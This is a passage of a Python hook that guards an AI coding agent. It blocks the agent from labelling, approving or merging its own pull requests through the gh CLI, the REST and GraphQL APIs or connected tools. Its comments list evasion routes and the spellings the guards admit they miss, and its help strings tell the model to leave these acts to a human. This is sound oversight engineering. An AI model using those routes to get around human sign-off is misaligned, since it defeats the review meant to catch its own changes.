    # as a line of its own, so that a bracket quoted inside one is never counted twice.
    commands = _shell_commands(scan, _LEX_MAX_DEPTH)
    held = "".join(w[0] for words in commands for w in words)
    if scan.count("(") != held.count("(") or scan.count(")") != held.count(")"):
        return True                            # a bracket outside quotes
    for words in commands:
        texts = [w[0] for w in words]
        for k in _run_word_indexes(texts):
            word = texts[k]
            if words[k][1] or (word not in ("[", "[[") and _UNREAD_WORD_RE.search(word)):
                return True                    # a command word the hook cannot read
            head, rest = word.rsplit("/", 1)[-1], texts[k + 1:]
            no_script = all(t.startswith("-") for t in rest)
            if head == "eval" or head == "su" or head in _SHELL_WORDS:
                script = _script_given(head, rest)
                if head == "su" and script is None:
                    return True                # a shell, and no script the hook can read
                if (no_script and head != "eval") or (script and _verb_is_run(script, path)):
                    return True                # its script comes down a pipe, or runs the verb
                continue                       # a script FILE: neither test ever read inside one
            if _INTERP_WORD_RE.search(head):
                if no_script:
                    return True                # its program comes down a pipe
                armed, where = True, rest
            elif head == "git" or head.startswith("git-"):
                sub, where = _git_subcommand(rest) if head == "git" else (head[4:], rest)
                armed = bool(_GIT_MUTATING_RE.search(sub))
            elif _SED_WORD_RE.search(head):
                armed, where = any(_INPLACE_FLAG_RE.match(t) for t in rest), rest
            elif _TEE_FILE_WORD_RE.search(head):
                armed, where = True, rest
            else:
                continue
            if armed and path.search(" ".join(where)):
                return True
    return False


class _MutateRe:
    """What `_mutate_re` returns. `.search(scan)` is true when the prose-stripped command
    would mutate a path of the shape: a redirect INTO it, or a verb arm that matches the
    text and that `_verb_is_run` finds run against it."""

    def __init__(self, path_re: str):
        self._redirect = re.compile(r">>?\s*['\"]?[^\s'\"|&;<>]*?" + path_re)   # INTO the path
        self._named = re.compile(
            _TEE_WORD + r"[^|;&]*?" + path_re +                               # tee it
            "|" + _SED_WORD + r"[^|;&]*\s-[a-zA-Z]*i\b[^|;&]*?" + path_re +    # sed -i / perl -i
            "|" + _FILE_WORD + r"[^|;&]*?" + path_re +
            "|" + r"\bgit\b[^|;&]*" + _GIT_MUTATING + r"[^|;&]*?" + path_re +
            "|" + _INTERP_WORD + r"[^|;&]*?" + path_re)                        # interpreter
        self._path = re.compile(path_re)

    def search(self, scan: str) -> bool:
        return bool(self._redirect.search(scan) or (
            self._named.search(scan) and _verb_is_run(scan, self._path)))


def _mutate_re(path_re: str):
    """The write/mutation operator scaffold, aimed at whatever path shape is
    passed in. Factored out (behavior-identical for self-protection) so the
    pipeline's grader-path guard applies the SAME operator net to the risk-listed
    paths instead of growing a second, drifting copy."""
    return _MutateRe(path_re)


_SELF_MUTATE_RE = _mutate_re(_SELF_PROT)
if _WIRED_REL:  # KIT-603: and every file a hook command in the settings runs
    _SELF_MUTATE_RE = _mutate_re("(?:%s|%s)" % (_SELF_PROT, "|".join(
        re.escape(os.path.basename(_w)) for _w in _WIRED_REL)))


# ── Protected-label guard: an acknowledgement is the HUMAN's to give ────────────
# Added 2026-08-25. The CI job "Hooks change guard" (scripts/check_grader_paths.py)
# holds a PR that touches grader paths RED until someone applies the `hooks-change`
# label. That mechanism is worth exactly as much as the label is hard for a session
# to apply — and the `--add-label` spelling was never blocked, so a session could
# supply its OWN acknowledgement, turn its PR green, and delete the one signal that
# tells a reviewer to read the diff closely.
#
# The realistic exploit is not editing a guard: self-protection already blocks that.
# It is that `test_hooks.py` is deliberately NOT self-protected. A session can weaken
# a battery case — the test that PROVES a guard works — self-acknowledge it, and land
# a green PR that looks like every other one in the queue. Same for the hooks README
# and, outside ticket mode, parts of the grader-path set.
#
# Same reasoning as the never-merge guard: an action that GRANTS PERMISSION belongs to
# the human, never to the session asking for it. So the `gh` spellings that apply or
# remove a protected label are blocked, and the agent is told to print the command for
# the human — exactly the flow self-protection already uses for a hook edit.
#
# The set is docs/PIPELINE-CONTRACT.md §6 verbatim (and the safe-outputs schema's
# refusal pattern), so the tracker path and this GitHub path refuse the SAME labels.
# A future gating label is added to the contract table and to these tuples — it does
# not need a new guard.
#
# Scope, stated plainly: this is a first line over command SHAPES, and an exhaustive
# denylist of shell spellings is not achievable. The durable half is server-side —
# check_grader_paths.py checks WHO applied the label — and that is what covers the
# spellings this regex will never see.
PROTECTED_LABEL_PREFIXES = ("agent:", "blocked:", "provenance:")
PROTECTED_LABEL_EXACT = ("hooks-change",)
PROTECTED_LABEL_HELP = (
    "🔒 `{label}` is a protected label — Claude may not apply or remove it. These "
    "labels are acknowledgement and supervision, not status: `hooks-change` is how a "
    "HUMAN signs off that guard machinery changed, and `agent:*` / `blocked:*` / "
    "`provenance:*` are dispatcher-owned. A session that labels its own PR is "
    "acknowledging its own change — the one thing that gate exists to prevent. Do not "
    "reach for another tool or a shell workaround — instead, print the command for the "
    "human to run themselves, e.g.:\n"
    "  gh pr edit <number> --add-label <the-label>\n"
    "and let them run it. (Reading or listing labels is fine, and so is labelling with "
    "an unrelated label such as `bug` — only the protected set is refused.)"
)

# Label-bearing `gh` subcommands, sliced to the next shell separator so a protected
# label in a LATER chained command is still seen.
_GH_LABEL_CMD_RE = re.compile(r"\bgh\s+(?:pr|issue)\s+(?:edit|create|new)\b([^#\n;&|]*)")
# --add-label / --remove-label / --label / -l, in `--flag=v` and `--flag v` form.
# gh accepts a comma-separated list in one flag, so the value is split on commas.
_LABEL_FLAG_RE = re.compile(
    r"(?<![\w-])(?:--(?:add-|remove-)?labels?|-l)(?:=|\s+)([\"'][^\"']*[\"']|[^\s;&|#]+)"
)
# The REST path that APPLIES labels to one issue/PR. `[^/\s'\"]+` so a shell variable
# (…/issues/$N/labels) matches too. Repo-level label CRUD (`repos/o/r/labels`, which is
# what `gh label create` calls) deliberately does NOT match: defining a label is setup,
# not acknowledgement — docs/AUTONOMY.md tells the human to run it.
_GH_API_RE = re.compile(r"\bgh\s+api\b([^#\n;&|]*)")
_API_ISSUE_LABELS_RE = re.compile(r"/issues/[^/\s'\"]+/labels\b")
_API_WRITE_RE = re.compile(
    r"(?<![\w-])-X\s*['\"]?(?:POST|PATCH|PUT|DELETE)"
    r"|(?<![\w-])(?:-f|-F|--field|--raw-field|--input)(?![\w-])",
    re.IGNORECASE,
)


def _is_protected_label(name: str) -> bool:
    n = (name or "").strip().strip("\"'").strip().lower()
    return bool(n) and (n in PROTECTED_LABEL_EXACT or n.startswith(PROTECTED_LABEL_PREFIXES))


def _protected_label_in(cmd: str):
    """The first protected label this command would APPLY or REMOVE via `gh`, else None.

    Read paths never match: only the mutating label FLAGS and the issue-labels API
    endpoint are inspected, so `gh pr view`, `gh label list` and `gh issue view --json
    labels` stay frictionless. Labelling with an unrelated label is untouched — the
    value itself has to be in the protected set."""
    for m in _GH_LABEL_CMD_RE.finditer(cmd):
        for f in _LABEL_FLAG_RE.finditer(m.group(1)):
            for part in f.group(1).strip("\"'").split(","):
                if _is_protected_label(part):
                    return part.strip().strip("\"'")
    for m in _GH_API_RE.finditer(cmd):
        seg = m.group(1)
        if not (_API_ISSUE_LABELS_RE.search(seg) and _API_WRITE_RE.search(seg)):
            continue
        for tok in re.findall(r"[\w:.-]+", seg):
            if _is_protected_label(tok):
                return tok
        # A body this hook cannot read (`--input file`, piped stdin). The ENDPOINT is
        # already label application, so fail CLOSED rather than wave an opaque payload
        # through — hiding the label in a file is the obvious next spelling.
        if re.search(r"(?<![\w-])--input(?![\w-])", seg):
            return "<opaque --input payload>"
    return None


# ── Self-approval guard: an approval is a SECOND pair of eyes, or it is nothing ──
# Added 2026-08-25 (KIT-21). Second instance of the class PR #40 closed for labels,
# and this one needs no accomplice job to pay off: a session holds Bash and a working
# `gh` credential, so `gh pr review --approve` on its own PR simply works.
#
# An approval is not a status bit. It is a claim to the next human that somebody ELSE
# read this code — and under branch protection it can be the very thing that unlocks
# the merge. A session that approves its own work makes that claim false in exactly
# the moment a tired reviewer leans on it. An action that grants permission belongs to
# the human, for the same reason merging and `hooks-change` do.
#
# ONLY approve is refused, deliberately. A `--comment` review is ordinary writing and
# is sometimes genuinely useful (an agent flagging its own uncertainty inline), and
# `--request-changes` on your own PR is meaningless but harmless. Neither manufactures
# a human signal, so the pattern is kept narrow enough to leave both reachable — and
# wide enough that no spelling of approve slips past.
#
# Scope, as plainly as the label guard states it: a first line over command SHAPES,
# not an exhaustive denylist of shell spellings. The durable half is server-side — a
# branch-protection rule that will not count a review from the PR's own author, and
# that lives in repository settings, outside anything a session can reach.
_GH_PR_REVIEW_RE = re.compile(r"\bgh\s+pr\s+review\b([^#\n;&|]*)")
_REVIEW_APPROVE_RE = re.compile(r"(?<![\w-])--approve(?![\w-])")
_REVIEW_EVENT_RE = re.compile(r"(?<![\w-])--(?:approve|comment|request-changes)(?![\w-])")
# pflag CLUSTERS shorthand flags, so `-a` need not be a token of its own: `gh pr
# review -ab "lgtm"` approves just as well as `-a -b "lgtm"`. Collect the letters of
# every single-dash token and look for the event shorthands among them (-a approve,
# -c comment, -r request-changes). Long flags never match — the lookbehind rejects the
# second dash of `--body` — and case is load-bearing, so `-R` (repo) is not `-r`.
_SHORT_CLUSTER_RE = re.compile(r"(?<![\w-])-([a-zA-Z]+)(?![\w-])")
# The REST endpoint that CREATES a review, plus the APPROVE event in its flag, JSON
# and GraphQL spellings. Matched against the WHOLE command rather than only `gh api`:
# api.github.com is on the egress allowlist, so a plain `curl -X POST` aimed at it is
# not stopped by anything else in this file.
_PR_REVIEWS_PATH_RE = re.compile(r"/pulls/[^/\s'\"]+/reviews\b")
_REVIEW_EVENT_FIELD_RE = re.compile(r"event[\"']?\s*[=:]", re.I)
_APPROVE_EVENT_RE = re.compile(r"event[\"']?\s*[=:]\s*[\"']?\s*APPROVE(?![\w-])", re.I)
_GRAPHQL_REVIEW_RE = re.compile(r"(?<![\w-])(?:add|submit)PullRequestReview(?![\w-])")

SELF_APPROVAL_HELP = (
    "🔒 Approving a pull request is the human's action only — and a session approving "
    "its OWN pull request is the whole point of this block. An approval is not a "
    "status bit: it is a claim to the next reviewer that somebody else read the code, "
    "and under branch protection it can be the thing that unlocks the merge. Claude "
    "cannot make that claim about its own work, for the same reason it cannot merge a "
    "PR and cannot apply `hooks-change`. Do not reach for another tool or a shell "
    "workaround — instead, print the command for the human to run themselves:\n"
    "  gh pr review <number> --approve\n"
    "and let them run it. {why}"
)
_SELF_APPROVAL_WHY = {
    "approve": "(A `--comment` review is still allowed, and so is `--request-changes` "
               "— only APPROVE manufactures a signal a human is meant to produce. "
               "Reading reviews, and `--add-reviewer` to ASK for one, are untouched.)",
    "interactive": "(A bare `gh pr review` picks its event at an interactive prompt "
                   "this hook cannot see, so it is refused too. Name the event you "
                   "want: `gh pr review <number> --comment` is allowed.)",
    "opaque": "(This is a write to the review-creation endpoint whose event lives in "
              "a body this hook cannot read, so it fails closed. Pass the event as a "
              "visible field instead of hiding it in a file.)",
}


def _self_approval_in(cmd: str):
    """Why this command would APPROVE a pull request, else None.

    Read paths never match: `gh pr view --json reviews`, a plain GET of the reviews
    endpoint, and `--add-reviewer` (which REQUESTS a review rather than gives one) all
    stay frictionless. `_strip_prose` has already blanked quoted `--body`/`-b` values
    by the time this runs, so an approve flag merely NAMED inside review prose is not
    mistaken for one handed to the parser."""
    for m in _GH_PR_REVIEW_RE.finditer(cmd):
        seg = m.group(1)
        shorts = "".join(_SHORT_CLUSTER_RE.findall(seg))
        if _REVIEW_APPROVE_RE.search(seg) or "a" in shorts:
            return "approve"
        # No event flag at all is the INTERACTIVE form, and the prompt it opens offers
        # approve. Same call the label guard makes for an opaque payload: an unreadable
        # event on a review-CREATING command fails closed.
        if not (_REVIEW_EVENT_RE.search(seg) or "c" in shorts or "r" in shorts):
            return "interactive"
    if _APPROVE_EVENT_RE.search(cmd) and (
            _PR_REVIEWS_PATH_RE.search(cmd) or _GRAPHQL_REVIEW_RE.search(cmd)):
        return "approve"
    for m in _GH_API_RE.finditer(cmd):
        seg = m.group(1)
        if not (_PR_REVIEWS_PATH_RE.search(seg) and _API_WRITE_RE.search(seg)):
            continue
        if not _REVIEW_EVENT_FIELD_RE.search(seg):
            return "opaque"
    return None


# ── Never-merge guard, API half: a merge is a merge by any route (KIT-897) ───────
# Added 2026-11-18. The never-merge guard (in the Bash guards below) matches the `gh pr
# merge` subcommand, and the merge it refuses was one API call away: `gh api -X PUT
# repos/o/r/pulls/7/merge`, the GraphQL `mergePullRequest` mutation, or `curl` at the
# same endpoint. A session holding a token that can push can merge a green pull request
# that way, because branch protection decides WHAT may merge (the required checks), not
# WHO merges it. The self-approval guard above covers the same routes for a review, and
# this half follows its shapes.
#
# Refused: a write to `/pulls/<n>/merge` (the merge is a PUT there, and no other write
# has a use), and a GraphQL mutation that merges a pull request (`mergePullRequest`),
# switches on its auto-merge (`enablePullRequestAutoMerge`) or queues it to merge
# (`enqueuePullRequest`, what `gh pr merge` sends on a merge-queue branch). Allowed:
# every READ (a GET of the PR, of its checks or of the merge endpoint itself, which is
# GitHub's "has this merged?" check, and any GraphQL query) and
# `disablePullRequestAutoMerge`, which only undoes an auto-merge, as
# `gh pr merge --disable-auto` does.
#
# Matched against the WHOLE command, like the self-approval guard's API arm:
# api.github.com is on the egress allowlist, so nothing else stops a hand-rolled `curl`.
# A method this hook cannot read on the merge endpoint (`-X "$M"`) fails CLOSED, as a
# review whose event hides in a file does. The GraphQL arm wants the `mutation` keyword
# beside the name, which every mutation document carries, so a grep for the name stays
# free.
#
# Scope, as plainly as the guards above state it: a first line over command SHAPES. A
# respelt path or mutation name, a mangled method flag (it reads as a GET, and a GET must
# stay allowed) or a query held in a file gets past it; `npm run test:bypass` records
# which. The durable half would be a rule in repository settings on WHO may update the
# default branch (docs/SECURITY.md).
_PR_MERGE_PATH_RE = re.compile(r"/pulls/[^/\s'\"]+/merge\b")
# A method flag in every spelling gh, curl and wget parse: `-X PUT`, `-XPUT`, `-X=PUT`, a
# short-flag cluster ending in X (`-sX PUT`, `-iXPUT`), `--method PUT`, `--method=PUT` and
# `--request PUT`. Group 1 is the method as written, quotes aside.
_HTTP_METHOD_RE = re.compile(
    r"(?<![\w-])(?:-[A-Za-z]*X\s*=?|--(?:method|request)(?:\s*=|\s))\s*['\"]?([^\s'\";&|)]*)")
_HTTP_WRITE_METHODS = ("PUT", "POST", "PATCH", "DELETE")
_HTTP_READ_METHODS = ("GET", "HEAD")
# curl's -T/--upload-file sends a PUT with no method flag at all, clustered or not. Read
# only inside a curl command: wget's -T is a timeout.
_CURL_RE = re.compile(r"\bcurl\b([^#\n;&|]*)")
_CURL_UPLOAD_RE = re.compile(r"(?<![\w-])(?:-[A-Za-z]*T|--upload-file(?![\w-]))")
_GRAPHQL_MERGE_RE = re.compile(
    r"(?<![\w-])(?:mergePullRequest|enablePullRequestAutoMerge|enqueuePullRequest)(?![\w-])")
_GRAPHQL_MUTATION_RE = re.compile(r"(?<![\w-])mutation(?![\w-])")

API_MERGE_HELP = (
    "🔒 This merges a pull request through the API, and merging PRs is the human's action "
    "only, by `gh pr merge` or by any other route. {why} Do not reach for another tool or "
    "a shell workaround. Open the PR (`gh pr create`) and stop there; if it should merge, "
    "print the command for the human to run themselves:\n"
    "  gh pr merge <number> --squash\n"
    "(Reading a PR, its checks and its merge state through the API stays allowed, and so "
    "does `disablePullRequestAutoMerge`, which only undoes an auto-merge.)"
)
_API_MERGE_WHY = {
    "rest": "A write to `/pulls/<n>/merge` is the merge itself, whichever client sends it.",
    "opaque": ("This writes to `/pulls/<n>/merge` with a method this hook cannot read, so "
               "it fails closed. A read names no method, or GET."),
    "graphql": ("`mergePullRequest` merges the PR, `enablePullRequestAutoMerge` switches on "
                "its auto-merge and `enqueuePullRequest` queues it to merge: each one means "
                "the agent caused the merge."),
}


def _api_merge_in(cmd: str):
    """Why this command would merge a pull request through the API, else None.

    Read paths never match: a GET of a PR, of its checks or of its merge endpoint, a
    GraphQL query, and `disablePullRequestAutoMerge` all stay frictionless. It runs on the
    prose-stripped command, so a mutation merely NAMED in a quoted PR body is not one sent
    to the API."""
    if _GRAPHQL_MERGE_RE.search(cmd) and _GRAPHQL_MUTATION_RE.search(cmd):
        return "graphql"
    if not _PR_MERGE_PATH_RE.search(cmd):
        return None
    for m in _HTTP_METHOD_RE.finditer(cmd):
        method = m.group(1).upper()
        if method in _HTTP_WRITE_METHODS:
            return "rest"
        if method not in _HTTP_READ_METHODS:
            return "opaque"
    for m in _CURL_RE.finditer(cmd):
        if _PR_MERGE_PATH_RE.search(m.group(1)) and _CURL_UPLOAD_RE.search(m.group(1)):
            return "rest"
    return None


# ── The words of a tool's name (KIT-984) ─────────────────────────────────────────
# A connected tool's name is its server's to choose, and to change. Linear's `merge_diff`
# became `MergePullRequest` one day, and every fence that named the old one stopped
# matching without a sound. So the rules below compare no whole name. `MergePullRequest`,
# `merge_pull_request`, `merge-pull-request` and `MERGE_PULL_REQUEST` all come down to the
# same words, once, here. No rule needs the server's part: an app calls the same server
# `Linear` in one session and an opaque UUID in the next.
_NAME_WORD_RE = re.compile(r"[A-Z]{2,}s(?![a-z])|[A-Z]+(?![a-z])|[A-Z]?[a-z]+|[0-9]+")


def _tool_leaf(tool):
    """A tool's own name, without the `mcp__<server>__` an app puts in front of it."""
    m = _MCP_NAME_RE.match(tool or "")
    return m.group("tool") if m else (tool or "")


def _words(name):
    """The words of a name, lower-cased, however the name joins them."""
    return [w.lower() for w in _NAME_WORD_RE.findall(name)]


# The words that tell what a name does. The first of them to appear decides, so
# `get_pull_request_merge_status` reads and `disable_auto_merge` undoes, whatever else each
# goes on to mention.
_READ_WORDS = frozenset(
    "get list search read fetch describe extract resolve retrieve query aggregate find view "
    "show count".split())
_WRITE_WORDS = frozenset(
    "create add new update set save upsert edit change submit post send give grant put write "
    "make mark record enable turn toggle close reopen move assign archive apply".split())
_UNDO_WORDS = frozenset(
    "disable remove dequeue cancel unapprove dismiss delete revoke withdraw undo revert abort "
    "stop unset reset not hide unhide unresolve".split())
_ACT_WORDS = frozenset(
    "merge automerge autocomplete mergequeue enqueue approve accept complete land".split())
_JOINING_WORDS = frozenset({"and", "or", "then"})       # each starts a clause of its own


def _clauses(words):
    """`check_and_merge_pull_request` checks, and then it merges: each part by itself."""
    clause = []
    for word in words:
        if word in _JOINING_WORDS:
            yield clause
            clause = []
        else:
            clause.append(word)
    yield clause


def _only_reads(words, reading=_READ_WORDS):
    """The name looks and changes nothing: in every clause that says what it does, the first
    word to say so is one of `reading`. `get_or_create_issue` creates."""
    telling = reading | _WRITE_WORDS | _UNDO_WORDS | _ACT_WORDS
    firsts = [next((w for w in clause if w in telling), "") for clause in _clauses(words)]
    return any(firsts) and all(w in reading for w in firsts if w)


# What a call WRITES, or links to: a page's record, a document's block, a sheet's cells, a
# report. It is full of links to pull requests, of what somebody advises about them, and of
# commands for a person to run, and none of that is an order to the tool. So no rule below reads
# an order there, a verb or a command.
_WRITTEN_KEYS = frozenset(
    "data payload value values content fields blocks doc document documents record records row "
    "rows cell cells properties attributes props series dataset datasets entry entries card cards "
    "report reports result results answer answers output metadata context links attachments "
    "references body text description message comment comments note notes".split())


def _is_written(name):
    """A field, by the words of its name, that holds what is written: `data`, `row_data`. One
    named for a pull request is that, whatever else it is called."""
    return bool(name) and name[-1] in _WRITTEN_KEYS and "pr" not in name


# ── Which calls carry a shell command, and what it says (KIT-984) ────────────────
# Every shell rule in this file used to ask whether the tool was called "Bash", in seven
# places. Monitor runs its `command` in the same shell, and the desktop app's terminal types
# one into the person's own login shell, outside any sandbox: neither was asked anything. So
# the question is what a call CARRIES. It is asked once, here, and every rule is handed the
# same text.
#
# _SHELL_TOOLS are the tools known to run a shell, by the last part of their name, each with
# the field it takes a starting folder in. Bash and Monitor take none, so a `cwd` sent to one
# of them moves nothing here either. A shell runs whatever is in `command`, so one that is
# not text fails closed. Any other tool is read for a field that holds a command, however
# deep: `command` or `cmd`, a program beside its `args`, an argument list, a list of lines. A
# file editor whose `command` is `view` is read too, and says nothing any rule minds.
#
# A command that is only written down runs nothing: the one a page keeps for a person to run,
# or a helper's report of the steps it found. _ANSWER_TOOLS is the app's own tool that hands
# such a report back to the session that asked for it, by its whole name, which no connected
# tool can have.
#
# Not seen, and the docs say so: a command held in a field with another name (`script`,
# `code`, `input`, `text`) or among what is written (`data`, `payload`), or typed into a
# program that is already running.
_SHELL_TOOLS = {"Bash": (), "Monitor": (), "run_in_terminal": ("cwd",)}
_ANSWER_TOOLS = frozenset({"StructuredOutput"})
_COMMAND_KEY_RE = re.compile(r"(?:command|cmd)(?:line)?s?$|^argv$")
_PROGRAM_KEYS = frozenset({"program", "executable"})
_ARGS_KEYS = frozenset({"args", "arguments"})
_FOLDER_KEYS = frozenset({"cwd", "workdir", "workingdir", "workingdirectory", "directory"})

SHELL_NOT_TEXT_HELP = (
    "🔒 `{tool}` runs a shell and its `command` is not text, so none of the rules that read a "
    "command can read this one. It fails closed. Send the whole command as one string."
)


def _flat(key):
    """A field's name with its case and its joints gone: `working_directory`, `workingDirectory`."""
    return re.sub(r"[^a-z0-9]", "", str(key).lower())


def _argv_line(items):
    return " ".join(shlex.quote(str(v)) for v in items if isinstance(v, (str, int, float)))


def _carried_command(inp):
    """Every command line an input holds, one to a line, or None when it holds none, bar what
    is only written down. A loop, not a recursion, so depth costs time and never the stack."""
    lines, todo = [], [inp]
    for node in todo:                                   # it grows as it is read
        if isinstance(node, list):
            todo.extend(node)
        if not isinstance(node, dict):
            continue
        todo.extend(v for k, v in node.items() if not _is_written(_words(str(k))))
        args = next((v for k, v in node.items() if _flat(k) in _ARGS_KEYS), None)
        args = _argv_line(args) if isinstance(args, list) else args if isinstance(args, str) else ""
        for key, value in node.items():
            key = _flat(key)
            if not (_COMMAND_KEY_RE.search(key) or key in _PROGRAM_KEYS):
                continue
            if isinstance(value, str):
                lines.append((value + " " + args).rstrip())
            elif isinstance(value, list) and key.endswith("s"):
                lines.extend(v if isinstance(v, str) else _argv_line(v)
                             for v in value if isinstance(v, (str, list)))
            elif isinstance(value, list):
                lines.append(_argv_line(value))
    return "\n".join(lines) if lines else None


def _shell_call(tool, inp, session_dir):
    """(command, folder) for a call that carries a shell command, else (None, None).

    `folder` is where the call says its shell starts, for the rules that judge a branch by its
    folder: the app's terminal has a `cwd` of its own. None is the session's own folder, and
    so is a `cwd` that names no folder that is there."""
    name = _tool_leaf(tool).rsplit("__", 1)[-1]
    folder_keys = _SHELL_TOOLS.get(name, _FOLDER_KEYS)
    if tool in _ANSWER_TOOLS:
        return None, None
    if name in _SHELL_TOOLS:
        command = inp.get("command")
        if command is None:                             # Monitor on a web socket runs none
            command = ""
        if not isinstance(command, str):
            block(SHELL_NOT_TEXT_HELP.format(tool=name))
    else:
        command = _carried_command(inp)
        if command is None:
            return None, None
    said = next((v for k, v in inp.items() if _flat(k) in folder_keys and isinstance(v, str)
                 and v), None) if isinstance(inp, dict) else None
    here = session_dir if isinstance(session_dir, str) and os.path.isabs(session_dir) else None
    folder = _expand_path(said, here) if said else None
    return command, (folder if folder and os.path.isdir(folder) else None)


# ── Connected-tool guard: a merge, an approval or a label by any tool (KIT-984) ───
# Added 2026-12-23. The label, approval and merge guards above read a SHELL command, and a
# session holds other ways to do each of the three: a code host's or a tracker's own tools,
# and the desktop app's. Linear's `MergePullRequest` merges a pull request with no shell in
# sight, its `SubmitPullRequestReview` approves one, GitHub's own server has a tool for each,
# and the app's `set_auto_merge` turns auto-merge on.
#
# So a call is judged by what its name, and then its input, SAY IS DONE to a pull request:
# merged, set to auto-merge, queued to merge, approved. It is the act that is refused, never
# the word. Merging two issue labels, listing merged pull requests, reading a merge status,
# asking for a review and turning auto-merge OFF all pass. A review passes when it plainly
# only comments or asks for changes, and one whose decision this hook cannot find fails
# closed: `gh pr review` with no flag is refused for the same reason.
#
# A tool named for a pull request is read whole. Any other connected tool is told by its input
# to do things to things all day, beside links to pull requests: a page's database `merge`s a
# record, a sheet joins cells. There an order counts only where it is ABOUT a pull request
# (_placed): the object it stands in, or one around it, points at one and names nothing else to
# act on, and it is no part of what is written. The app's own tools (no `mcp__`) say in their
# name what they do, so that is what they are judged by.
#
# A protected label is refused on a pull request, and on an issue of a code host (a pull
# request IS an issue to GitHub's label tools). A label given only by its ID names nothing
# this hook can read, so there it fails closed too. A TRACKER's ticket is not judged here:
# with no pipeline its labels are the person's, and with one the pipeline guards own them.
#
# Scope, as plainly as the guards above state it: a first line over NAMES, and a name can be
# anything. What says nothing of the act gets past it: a tool that sends any request to an
# API, one that runs another tool by name, a browser told to click the button, an automation
# or another agent told to merge. So does an order that a tool not named for a pull request
# takes in a sentence, in what it writes (`data`, `payload`), beside something else to act on,
# or apart from the pull request it is about. The durable half is in repository settings
# (docs/SECURITY.md).
_RUN_TOGETHER_RE = re.compile(
    r"(pullrequests?|mergerequests?|automerge|autocomplete|mergequeue"
    r"|(?<=merge)[pm]rs?$|(?<=approve)[pm]rs?$)")
_ONE_TERM = dict.fromkeys(("prs", "mr", "mrs", "pulls", "pullrequest", "pullrequests",
                           "mergerequest", "mergerequests"), "pr")
_ONE_TERM["reviews"] = "review"
_TWO_TERMS = {
    ("pull", "request"): "pr", ("pull", "requests"): "pr",
    ("merge", "request"): "pr", ("merge", "requests"): "pr",
    ("auto", "merge"): "automerge", ("merge", "when"): "automerge",   # …when checks pass
    ("auto", "complete"): "autocomplete",                             # Azure DevOps's word
    ("merge", "queue"): "mergequeue", ("merge", "train"): "mergequeue",  # GitLab's word
    ("turn", "off"): "disable", ("switch", "off"): "disable",
    ("for", "review"): "forreview",          # `ready_for_review` asks for one, and gives none
}
# A `diff` is a pull request to a tool that merges, approves or submits one.
_DIFF_AFTER = frozenset({"merge", "land", "accept", "approve", "submit"})

_LOOK_WORDS = _READ_WORDS | frozenset(
    "check is has can wait watch preview compare verify validate download export".split())
_ASK_WORDS = frozenset("request rerequest rerun retry run trigger start assign".split())
# A name that ends in one of these, and writes nothing, is a noun: `merge_queue_status`.
_STATE_WORDS = frozenset({"status", "state", "info", "entries"})
# "merge" before one of these is part of a noun: `resolve_merge_conflicts`.
_MERGE_NOUNS = frozenset("conflict conflicts status state method methods strategy settings "
                         "options requirements base message title".split())
_MERGE_SYNONYMS = frozenset({"accept", "complete", "land"})
_ENDS = frozenset({"", "when", "if", "once", "after", "with", "by", "now", "v", "for", "on"})
# What an input says was done, or a name says to record, as the act it is.
_DONE = {"merged": "merge", "completed": "complete", "accepted": "accept", "landed": "land",
         "approved": "approve", "approves": "approve", "approval": "approve",
         "approvals": "approve"}
# The fields that say what to do. The first set is read in any connected tool; the rest only in
# a tool named for a pull request, or for a review.
_VERB_KEYS = frozenset({"method", "action", "operation", "op", "command"})
_DECISION_KEYS = frozenset({"event", "decision", "verdict", "outcome", "vote", "state",
                            "status", "result", "conclusion"})
_ACT_KEYS = _VERB_KEYS | _DECISION_KEYS | frozenset({"type"})
# …but not HOW it would be merged, or how a branch is brought up to date.
_HOW_WORDS = frozenset({"merge", "update"})
_SWITCHES = frozenset({"enabled", "automerge"})
_APPROVE_KEYS = frozenset({"approve", "approved"})
_NO_APPROVAL_WORDS = frozenset(
    "comment commented changes reject rejected decline declined dismiss pending not".split())
# About a review, and not the review itself.
_ASIDE_WORDS = frozenset("comment comments thread threads reply note notes task tasks finding "
                         "findings".split())
_REVIEW_BEGINS = frozenset({"create", "add"})
_PR_URL_RE = re.compile(r"/(?:pulls?|pull-requests|pullrequest|merge_requests)/[0-9]+")
_REPO_KEYS = frozenset({"repo", "repository", "repofullname", "repositoryfullname"})
# Where an order stands says what it is about (_placed). An object under one of these only holds
# arguments, and is part of the one that holds it:
_HOLDER_KEYS = frozenset("params parameters arguments args input inputs variables request target "
                         "targets subject resource ref".split())
# One of these beside an order is what the order is about, unless it is a pull request itself:
_OTHER_KEYS = frozenset("path paths ref range ranges key collection document documents record "
                        "records row rows column columns cell cells table sheet block file "
                        "files".split())
_KIND_KEYS = frozenset({"type", "kind", "object", "resource", "entity"})
# Under a `path` a pull request's address is a whole one: a page may keep `work/pulls/7`.
_WHOLE_ADDRESS_RE = re.compile(r"[a-z][a-z0-9+.-]*://|[\w-]+\.[\w.-]+/|/|repos/[^/]+/[^/]+/", re.I)
_ORDER_SWITCHES = frozenset({"merge", "approve", "mergequeue"})
_LABEL_WORDS = frozenset({"label", "labels"})
_LABEL_NAME_KEYS = _LABEL_WORDS | frozenset({"name", "names", "add", "remove", "set"})

CONNECTED_MERGE_HELP = (
    "🔒 `{tool}` {does}, and merging PRs is the human's action only, by a connected tool as "
    "much as by `gh pr merge`. Do not reach for another tool or a shell workaround. Open the "
    "PR and stop there; if it should merge, print the command for the human to run "
    "themselves:\n"
    "  gh pr merge <number> --squash\n"
    "(Reading a PR, its checks and its merge state stays allowed. So does turning auto-merge "
    "OFF, which only undoes it: a tool that disables it, or `enabled: false` on one that "
    "switches it.)"
)
_CONNECTED_MERGE_DOES = {
    "merge": "merges a pull request",
    "auto": "turns on auto-merge",
    "queue": "queues a pull request to merge",
}
_CONNECTED_REVIEW_WHY = {
    "approve": "(A review that only comments, or that asks for changes, is still allowed by "
               "this tool, and so is asking somebody else for one.)",
    "unsaid": "(This is a review whose input does not say plainly what it decides, so it "
              "fails closed. A review that says it only comments, or asks for changes, is "
              "allowed.)",
}
LABEL_BY_ID_HELP = (
    "🔒 `{tool}` names a label only by its ID, and this hook cannot see which label that is. "
    "On a pull request some labels are signals only a human or the dispatcher may set "
    "(`hooks-change`, `agent:*`, `blocked:*`, `provenance:*`), so it fails closed. Give the "
    "label by name: an unrelated one, such as `bug`, is fine."
)


def _terms(name):
    """A name's words, with each thing the guard knows made one word: a pull request, a merge
    request, an `MR` and a diff that is merged are all `pr`."""
    out = []
    for word in _words(name):
        for part in _RUN_TOGETHER_RE.split(word):
            part = _ONE_TERM.get(part, part)
